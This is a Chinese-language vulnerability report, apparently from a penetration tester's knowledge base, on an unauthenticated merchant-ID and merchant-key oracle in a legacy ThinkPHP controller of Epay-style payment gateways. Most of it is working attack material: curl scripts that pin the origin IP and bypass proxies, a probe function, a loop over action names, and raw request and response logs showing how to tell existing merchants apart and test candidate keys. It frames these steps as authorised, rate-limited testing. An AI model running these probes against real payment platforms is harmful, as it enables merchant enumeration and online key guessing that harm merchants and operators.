# 易支付系 ThinkPHP「s= 路由模式」遗留 Obsolete 控制器 —— 零鉴权商户 ID 存在性 + 商户密钥校验 oracle

## 一句话结论
`/index.php?s=/api/Obsolete&act=query` 零 Cookie、零 Token、零签名直入业务层。服务端顺序是**先查商户 → 再判参数空 → 再比商户密钥**，因此同一个只读 GET 构成三档逐字节可分的 oracle：能匿名判定任意 `pid` 是否为本平台真实商户，并顺带成为「候选商户密钥是否被服务端接受」的校验器。全程无频控、无 429。写语义（`act=order`）未触发、未取得任何业务数据。

## 三档 oracle + 路由层基线（一次记清，别串用）

| 请求 | 状态码/体积 | sha256 前缀 | 正文 | 语义 |
|---|---|---|---|---|
| `GET /index.php?s=/api/zzz_nonexist/index` | 200 / **28B** | `543c542cdc98d7b0…` | `{"code":-4,"msg":"No Route"}` | 阴性对照：控制器未登记 |
| `GET /index.php?s=/api/Obsolete` | 200 / **27B** | `f9349ee3d11a2678…` | `{"code":-5,"msg":"No Act!"}` | **控制器已登记**（与 28B 逐字节不同即成立） |
| `GET /index.php?s=/api/Obsolete&act=query` | 200 / **40B** | `f2ab566edae09beb…` | `{"code":-3,"msg":"商户ID不能为空"}` | 第一档基线（act 已分派、进业务前置） |
| `…&act=query&pid=999999&key=<32×0>` | 200 / **37B** | `11c09d412d743c…` | `{"code":-3,"msg":"商户ID不存在"}` | **pid 不存在** |
| `…&act=query&pid=1000&key=<32×0>` | 200 / **38B** | `7059de921c627c40…` | `{"code":-3,"msg":"商户密钥错误"}` | **pid 存在**（未落「不存在」，进到密钥校验） |

三档体积 40 / 37 / 38 逐字节可分、sha 互不相同，且同一状态多次请求回包完全一致（非随机抖动）。

> 关键推理链（可直接写报告）：唯一变量换成 `pid` 后，响应从「商户ID不存在」翻成「商户密钥错误」⇒ 商户查库先于密钥比对；`key` 填 32 个 0（绝不可能正确）依然能推进到「密钥错误」，说明 key 值不被前置门消费 ⇒ oracle 的根因是**验签/密钥校验未前置于业务前置检查**（auth-validate control 类缺陷）。

## 前置条件
- 目标为易支付/彩虹易支付（Epay / 秋风支付）系 PHP 支付网关，ThinkPHP 部署且 `s=` 兼容路由开启。
- 零账号 / 零 Cookie / 零 Authorization / 零签名凭据。
- `curl -sk --noproxy '*'` **直连**（走平台 mitm/HTTP 代理会 TLS EOF 或改写响应 → 全阴性假结论）。
- 本族常见 **DNS 坏 A 记录**：公网 A 记录指向的 IP 443 不可达（curl rc=7）。必须 `--resolve <host>:443:<origin_ip>` 钉源站，否则会误判「站点已下线」。
- 串行间隔 ≥3s；只做点值抽样，**不做 pid 区间枚举、不做字典式凭据强度验证**（建议 ≤50 发/入口、≤5 分钟）。

## 复现步骤

### 步骤 0：链路自检 + 阴性对照（必做）
```bash
HOST='<pay-host>'; IP='<origin_ip>'; H="https://$HOST"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 25 -A "$UA" --http1.1 --max-redirs 0 --resolve "$HOST:443:$IP")

curl "${C[@]}" "https://$HOST/index.php?s=/api/zzz_nonexist/index" -o b0.txt -w '%{http_code} %{size_download}\n'
cat b0.txt      # 期望 200 / 28B / {"code":-4,"msg":"No Route"}
```
若这里拿到的是统一兜底页、边缘 WAF 页或 404 HTML，而不是业务 JSON，则后面所有阴性结论作废（先分辨是连接层失败还是应用层失败）。

### 步骤 1：证明控制器已登记（差分，不是猜）
```bash
curl "${C[@]}" "https://$HOST/index.php?s=/api/Obsolete" -o b1.txt -w '%{http_code} %{size_download}\n'
cat b1.txt      # 期望 200 / 27B / {"code":-5,"msg":"No Act!"}
```
判据：27B「No Act!」与步骤 0 的 28B「No Route」**逐字节、sha 均不同** ⇒ `Obsolete` 控制器在 `s=` 路由表内真实登记，只是缺 action。若这里也回 28B「No Route」，则「控制器已登记」不成立，整条 oracle 作废。

### 步骤 2：三档 oracle（主判据）
```bash
K=$(printf '0%.0s' $(seq 1 32))   # 32 个 0，值任意；只要求字段存在
probe(){ curl "${C[@]}" -o b.txt -w '%{http_code} %{size_download}B ' "$1"; sha256sum b.txt | cut -c1-16; cat b.txt; echo; sleep 3; }

probe "https://$HOST/index.php?s=/api/Obsolete&act=query"                          # 40B 商户ID不能为空
probe "https://$HOST/index.php?s=/api/Obsolete&act=query&pid=999999&key=$K"        # 37B 商户ID不存在
probe "https://$HOST/index.php?s=/api/Obsolete&act=query&pid=1000&key=$K"          # 38B 商户密钥错误 ⇒ 1000 存在
```

**判据**：37B（不存在）vs 38B（存在）vs 40B（空参基线）。文案 + sha 双重判定，不要只看长度。

### 步骤 3：当密钥校验器用（授权范围内，只读收口）
把 `pid` 固定为步骤 2 已确认存在的商户，`key` 换成候选值：
```bash
probe "https://$HOST/index.php?s=/api/Obsolete&act=query&pid=1000&key=<候选密钥>"
```
- 仍回 38B「商户密钥错误」⇒ 该候选 key 未被服务端接受；
- 若回包跳出这三档（进入业务数据 / 其它签名档）⇒ 说明 key 被接受，**立即停止**，只做只读确认，不得再触发 `order`/`submit`/`notify` 等写或资金动作。

### 步骤 4：边界与路由语义（只读，防误判）
```bash
# ① act=order 与 act=query 共享同一商户查库前置（凭据校验先于业务逻辑，写语义未被触发）
probe "https://$HOST/index.php?s=/api/Obsolete&act=order&pid=999999&key=$K"   # 与步骤 2 的 37B 同 sha

# ② 路径第三段不参与 action 解析：别把 /api/Obsolete/query 当成 act=query
for a in index test info query list submit notify debug upload pay; do
  probe "https://$HOST/index.php?s=/api/Obsolete/$a"
done
# 十发应全为 200 / 27B / 同一 sha「No Act!」
```
这一步是**避免假阴性**的关键：如果只按「控制器/方法」的常规路径形态打（`/api/Obsolete/query`），会十发全落 27B「No Act!」，从而错误地得出「控制器没有 action 可打」的结论。action 只从 `act=` 查询参数取。

## 判据速查
| 观测 | 结论 |
|---|---|
| `s=/api/<随机名>/<任意>` → 200/28B「No Route」 | 阴性对照，说明路由层在工作（不是兜底页） |
| `s=/api/Obsolete` → 200/27B「No Act!」 | **控制器已登记**（与 28B 差分成立） |
| `s=/api/Obsolete/<任意段>` → 27B 同 sha | 路径段不参与 action 解析，必须用 `act=` |
| `act=query` 空参 → 40B「商户ID不能为空」 | 第一档基线，act 已分派进业务层 |
| `act=query&pid=<x>` → 37B「商户ID不存在」 | pid 不存在 |
| `act=query&pid=<x>` → 38B「商户密钥错误」 | **pid 存在**，同时可当密钥校验器 |
| `act=order` 与 `act=query` 同 sha | 共享商户查库前置，凭据校验先于业务逻辑 |
| 所有 pid 回包完全同形 | oracle 不成立，或链路/代理层被改写 |

## 常见失败原因
1. **走平台 mitm/HTTP 代理**：TLS EOF 或响应体被改写 → 全阴性假结论。必须 `--noproxy '*'`（python 用 `trust_env=False`）。
2. **DNS 坏 A 记录**：不 `--resolve` 钉源站，curl rc=7，被误判成「站点下线」。先看是连接层还是应用层失败。
3. **打错路由形态**：把 action 放到路径段（`/api/Obsolete/query`）→ 恒 27B「No Act!」；`act` 只能走查询参数。
4. **用 `s=/api/Obsolete` 的 27B 当 oracle**：它只证明控制器登记，不证明业务可达，必须补 `act=query`。
5. **漏传 `key` 或字段名写错**：会落到另一条分支，别把它的返回当「不存在」。
6. **只比长度**：长度可能随部署/编码微调，判据以**文案 + sha256** 为准。
7. **只试 pid=1 / 99999999 就下结论**：本族真实商户常在 4 位短号段（如 1000），先拿正控再下结论。
8. **请求过密**：先降速重测，勿把限流当二分结论。
9. **把「商户密钥错误」当鉴权绕过**：它只证明 pid 存在、密钥未被接受；业务未执行、资金未动、无数据读取。
10. **跨入口套用判据**：`/api.php`、`/mapi.php`、`/submit.php` 那套 37B/38B、38B 双态、1824B/1827B 的判据与本条 `s=` 路由面的 40B/37B/38B 不是同一组（见下「与已有知识的关系」）。

## 证伪条件
1. `s=/api/Obsolete` 回 28B「No Route」→ 控制器未登记，本条不成立；
2. `act=query&pid=<真实商户>&key=<32×0>` 回 37B「商户ID不存在」→ 三档退化为两档，pid 存在性判定不成立；
3. 不同 pid 的响应在文案与 sha 上完全一致 → 链路/代理层被改写或该实例未暴露 oracle；
4. `act=query` 空参与带参回包同形 → act 未被分派，oracle 不成立。

## 影响与边界
- **影响**：任意匿名者可 1–2 发判定任意 `pid` 是否为本平台真实商户，并为授权内的弱凭据/弱密钥验证提供精确打击面；额外可当作商户密钥的在线校验器（突破点仅有「密钥是否被接受」这一个比特）。
- **未取得**：任何商户密钥明文、余额、结算记录、订单列表；未做 pid 区间枚举；未发起支付/退款/转账/提现；`act=order` 的写语义未被触发。
- **定级**：medium（信息暴露 + 鉴权校验顺序缺陷；单看存在性 oracle 可定 low）。归类 `info-leak`，根因属 `auth-validate control`。

## 与已有知识的关系
- 本产品族的 `/api.php`（37B/38B）、`/mapi.php`（38B 双态，必须 POST 三字段 `act/pid/key`）、`/submit.php`（1827B/1824B，不消费 sign）三入口 oracle 已有独立条目；建议一并参考：`i6ls-api-php-merchant-pid-existence-oracle-37b-38b`。
- 本条覆盖的是**另一个入口面**：ThinkPHP `s=` 路由 `/index.php?s=/api/<Controller>`，回包字节集（40/37/38B）与上述三者均不同，**不可跨入口套用长度经验**。其新增价值有两点：①「27B「No Act!」vs 28B「No Route」」的路由层差分法，可用来判定任意控制器是否真实登记——这是纯路由层面的枚举判据，不依赖业务语义；② 证明同一 Controller 的 `act=` 面在多个入口脚本下均可达，且 `act=order` 与 `act=query` 共用同一条「查商户 → 判空 → 比密钥」前置链。
- 同产品族 `/api.php` 曾因 `key[]` 数组入参触发 ThinkPHP TypeError 500 调试页（泄露控制器命名空间 `app\controller\api\Obsolete`），可与本条交叉印证「遗留 Obsolete 控制器长期未下线」这一事实。

## 原始请求 / 回包留档

### 路由层基线
```http
GET /index.php?s=/api/zzz_nonexist/index HTTP/1.1
Host: <pay-host>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 28

{"code":-4,"msg":"No Route"}
```
```http
GET /index.php?s=/api/Obsolete HTTP/1.1
Host: <pay-host>

HTTP/1.1 200 OK
Content-Length: 27

{"code":-5,"msg":"No Act!"}
```

### 三档 oracle
```http
GET /index.php?s=/api/Obsolete&act=query HTTP/1.1
Host: <pay-host>

HTTP/1.1 200 OK
Content-Length: 40

{"code":-3,"msg":"商户ID不能为空"}
```
```http
GET /index.php?s=/api/Obsolete&act=query&pid=999999&key=00000000000000000000000000000000 HTTP/1.1
Host: <pay-host>

HTTP/1.1 200 OK
Content-Length: 37

{"code":-3,"msg":"商户ID不存在"}
```
```http
GET /index.php?s=/api/Obsolete&act=query&pid=1000&key=00000000000000000000000000000000 HTTP/1.1
Host: <pay-host>

HTTP/1.1 200 OK
Content-Length: 38

{"code":-3,"msg":"商户密钥错误"}
```

### 共享前置（只读边界确认）
```http
GET /index.php?s=/api/Obsolete&act=order&pid=999999&key=00000000000000000000000000000000 HTTP/1.1
Host: <pay-host>

HTTP/1.1 200 OK
Content-Length: 37

{"code":-3,"msg":"商户ID不存在"}    ← 与 act=query 同 sha（11c09d41…）
```